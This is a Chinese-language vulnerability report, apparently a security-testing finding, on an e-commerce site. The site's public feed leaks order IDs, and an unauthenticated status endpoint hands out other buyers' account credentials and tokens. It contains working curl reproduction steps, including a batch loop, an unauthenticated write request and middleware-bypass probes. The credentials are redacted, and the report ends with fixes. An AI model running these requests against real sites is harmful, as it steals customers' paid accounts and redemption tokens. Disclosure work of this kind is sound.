# siren.cam：/api/feed 公开 orderId + /api/checkout/status 零鉴权 → 匿名批量取他人成品账号与兑换 token

> 本条由两条 finding 合并：原 finding#958（`/api/checkout/status` 零鉴权读订单对象，medium）+
> 本次 finding#978（`/api/feed` 公开真实 orderId，串联后升级 critical）。合并后判据、边界与负结果全部保留。

## 一、漏洞概述

| 环节 | 端点 | 缺陷 |
|---|---|---|
| ① orderId 泄露 | `GET /api/feed` | 无鉴权返回「最近成交播报」，事件 `id` 以 `f-ord_` 前缀直接携带**真实订单号**，把不可枚举的 orderId 变成公开输入 |
| ② 访问控制验证读取 | `GET /api/checkout/status?orderId=` | 无 Cookie / 无 Authorization / 无所有权校验，仅凭 orderId 即返回完整订单对象；`isPaid=true` 时 `credentials` 含**明文成品账号邮箱、密码、余额与兑换 token** |

单看 ② 只是 medium（订单对象可读，但 orderId `ord_+7位base36` 实测不可枚举）；
① 把 orderId 公开后，两者串联成**匿名批量数据获取链**，可直接拿到可兑现的成品账号与兑换凭证 → critical。

## 二、影响

纯匿名（无账号、无 Cookie、无 Token、无 Referer）：

1. 从 `/api/feed` 批量取真实 orderId（去 `f-` 前缀）；
2. 逐个直读他人**已完成付款**订单的凭据；
3. 实测 4 笔已完成订单全部命中，合计 110 USD 余额 + 4 个可兑现 token（三种真实格式前缀：`HSC-` / `SRN-` / `NEX-`）。

> 凭据原值（邮箱/口令/token）在本条正文中一律脱敏为 `<REDACTED>`；原始响应留存于任务证据目录。

**根因**：`/api/checkout/status` 把 orderId 当作唯一凭据（security-by-obscurity），而 `/api/feed` 又主动公开 orderId，等于把「密钥」印在首页。

## 三、复现步骤

### 3.1 环境
- curl 8.x，`-sS -k --http1.1`；全部请求**无 Cookie / 无 Authorization / 无 Referer**。
- 直连（`--noproxy '*'`），代理可能改写响应造成假阴性/假阳性。

### 3.2 从公开成交播报取真实 orderId
```bash
curl -sS -k --http1.1 "https://<target>/api/feed"
```
```json
{"success":true,"events":[
 {"id":"f-ord_ko6hmwl","username":"xtacy***97","product_name":"Starter Account","balance":10,"country_code":"US","created_at":1793180499958},
 {"id":"f-ord_rnzw3jk","username":"buyer***24","product_name":"Pro Account Tier","balance":50,"country_code":"US","created_at":1793178242076},
 {"id":"f-ord_78i1znn","username":"buyer***91","product_name":"Pro Account Tier","balance":50,"country_code":"US","created_at":1793175845821},
 {"id":"f-ord_8jx2scm","username":"buyer***26","product_name":"Pro Account Tier","balance":50,"country_code":"US","created_at":1793174742026},
 {"id":"f-1","username":"jake_m2001", "...":"..."}]}
```
- `id` 去掉前缀 `f-` 即真实 orderId；`f-1`~`f-6` 为静态种子数据，带 `f-ord_` 前缀的才是真实订单。
- 稳定性：间隔 20 秒两次采样 id 集合完全一致。
- 15 种分页参数（limit/page/offset/since/before/cursor/page_size/size/count/take/skip/n）均固定返回 10 条：未放大但也未失效。

### 3.3 匿名直读他人已完成订单凭据
```bash
curl -sS -k --http1.1 "https://<target>/api/checkout/status?orderId=ord_ko6hmwl"
```
```json
{"success":true,"orderId":"ord_ko6hmwl","referenceCode":null,"status":"COMPLETED","isPaid":true,
 "customerId":null,
 "credentials":{"email":"<REDACTED>","password":"<REDACTED>","balance":10,
 "proxy_country":"CA","proxy_state":"Ontario","proxy_city":"Sarnia","token":"<REDACTED>",
 "proxyLocation":"CA / Ontario / Sarnia"}}
```

### 3.4 批量命中（证明非个例）
```bash
for oid in ord_ko6hmwl ord_rnzw3jk ord_78i1znn ord_8jx2scm; do
  curl -sS -k --http1.1 "https://<target>/api/checkout/status?orderId=$oid"; echo
done
```
4/4 全部 `HTTP 200`、`isPaid=true`、`credentials` 非空（邮箱/口令/余额/token 均为服务端真实数据行）。

### 3.5 证伪条件排除（证明不是前端硬编码演示数据）
```bash
# a) 自建未付款订单的 credentials 必须为 null
curl -sS -k --http1.1 -X POST "https://<target>/api/checkout" -H 'Content-Type: application/json' \
     --data-binary '{"tierId":"tier-10","coin":"TRON"}'
# → {"success":true,"orderId":"ord_53dlpsz","referenceCode":"SI-6KFBAX","totalAmount":4.99,...}
curl -sS -k --http1.1 "https://<target>/api/checkout/status?orderId=ord_53dlpsz"
# → credentials: null

# b) 泄露凭据不来自公开 JS：抓首页 + home/track/recover/checkout/admin 共 7 个 chunk 后
grep -rl "<邮箱域名>\|<口令片段>\|<token 前缀>" js/*.js home.html    # → 0 命中
```
=> `credentials` 由服务端按 `isPaid` 从库存表取出后下发，泄露的是数据库真实行。
**证伪条件**：若自建未付款订单也返回非空 credentials，或泄露凭据能在公开 JS 中找到硬编码，则本条不成立——实际两者均不出现。

## 四、原 /api/checkout/status 独立复现（保留，用于纯 IDOR 定性）

零凭据建单只为拿一个测试对象（不属于漏洞点）：
```bash
curl -sS -k --http1.1 -X POST "https://<target>/api/checkout" -H 'Content-Type: application/json' \
  --data-binary '{"tierId":"tier-10","productName":"...","quantity":1,"totalAmount":4.99,"paymentMethod":"crypto","coin":"TRON"}'
# → 200 {"success":true,"orderId":"ord_h4lu7nx","referenceCode":"SI-6HLD4X","customerId":"cust_7ebcdb23dcc5c656",...}

curl -sS -k --http1.1 "https://<target>/api/checkout/status?orderId=ord_h4lu7nx"
# → 200 / 402B 完整订单对象（schema 含 credentials 与 verificationToken 字段），无 Set-Cookie
```
跨对象复核：同一无凭据连接读 `ord_4ye4qhi`/`ord_friyirz`/`ord_iv8lv1j`/`ord_m5gw12t`（分属 4 个不同 customerId）全部 200 ⇒ 无所有权绑定。
鉴权缺失证明：带 `Cookie: session=deadbeef; token=x` 与不带 Cookie 返回对象 diff 为空 ⇒ 根本不存在会话授权逻辑。

前端下发逻辑（`/_next/static/chunks/app/checkout/page-*.js`）：
```js
t.isPaid && t.credentials && (el(t.credentials), t.verificationToken && q(t.verificationToken), R("paid"), ...)
```

同面旁证（写方向亦无校验）：
```bash
curl -sS -k --http1.1 -X POST "https://<target>/api/checkout/notify-sent" -H 'Content-Type: application/json' \
  --data-binary '{"orderId":"ord_tl963mb","txHash":"cccc3333"}'
# → 200 {"success":true}，无需 referenceCode；随后 status 中 claimedTxid 变为提交值
```

## 五、边界复核（阴性结论留档，勿重复走）

| 测试 | 结论 |
|---|---|
| orderId 枚举 | **不可枚举**：13 笔样本 `ord_+7位小写base36`，数值不递增；自建 id 相邻 ±1..±5 共 24 个全 404；`ord_*`/`ord_%`/逗号/管道/`[]` 全 404。故"批量拉卡"只能靠 ① 的 /api/feed 供号 |
| 参数变体 | `orderId[]=` → "Order ID is required"；逗号拼接 → "Order not found"；`POST` → 405；大写 `ORDERID/orderid` → "Order ID is required"；`%` → "Order not found"；传 `referenceCode`（SI-xxxxx）→ "Order not found"；重复参数取第一个 |
| 速率限制 | 连续 60 次不存在 orderId（404）不触发 429 |
| 第二通道 /api/track | 有额外校验：`?orderId=ord_ko6hmwl&email=<原订单邮箱>` → `{"found":false,"error":"No matching order located"}` |
| admin 发卡面 | 6 种 `x-middleware-subrequest` 变体（middleware / ×5 重复 / pages/_middleware / src/middleware）打 `/api/admin/orders`、`/api/admin/hsc-sync`、`/api/admin/stats` → 一律 401 `{"error":"Unauthorized: Admin authentication required"}`，**CVE-2025-29927 不成立** |
| /api/recover | 本轮固定 25~30s 超时（HTTP 000，body 已发出 0 字节返回）；GET 带伪造 Bearer → "Session expired or invalid."。与获卡链解耦 |

## 六、修复建议

1. `/api/feed` 只下发脱敏事件 id（如 `evt_<rand>`），**绝不下发 orderId**。
2. `/api/checkout/status` 绑定 `customerId`/会话所有权校验；匿名查询需 `orderId + referenceCode/recoveryToken` 双因子。
3. `credentials` 只在属主会话下、且 `isPaid=true` 时下发，且单独走一个受保护端点。
4. `/api/checkout/notify-sent` 增加鉴权与 `referenceCode` 校验。